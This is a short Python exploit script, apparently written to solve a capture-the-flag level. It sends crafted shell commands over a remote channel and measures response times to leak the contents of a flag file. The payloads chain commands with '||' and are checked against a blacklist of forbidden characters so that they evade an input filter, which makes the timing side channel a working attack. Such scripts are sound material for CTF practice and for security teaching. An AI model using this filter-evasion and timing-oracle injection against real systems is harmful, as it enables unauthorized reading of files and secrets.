#!/usr/bin/env python3
import time

import solve_level4_timing_oracle as o

for path in ["flag.txt", "*", ".*", "????.???"]:
    for pat in ["FLAG-", "ZZZ"]:
        payload = f"grep -i ^{pat} {path}||python3 -m timeit"
        if any(ch in payload for ch in "bdksc'/<>&$"):
            print("skip", path)
            break
        client, chan = o.connect()
        t0 = time.time()
        chan.send(payload + "\n")
        text = ""
        done = False
        end = time.time() + 3.0
        while time.time() < end:
            while chan.recv_ready():
                text += chan.recv(8192).decode("utf-8", "replace")
                if payload in text and "Command executed" in text.split(payload, 1)[-1]:
                    done = True
                    end = 0
                    break
            time.sleep(0.03)
        print(path, pat, "dt", round(time.time() - t0, 2), "done", done, repr(text[-80:]))
        chan.close()
        client.close()
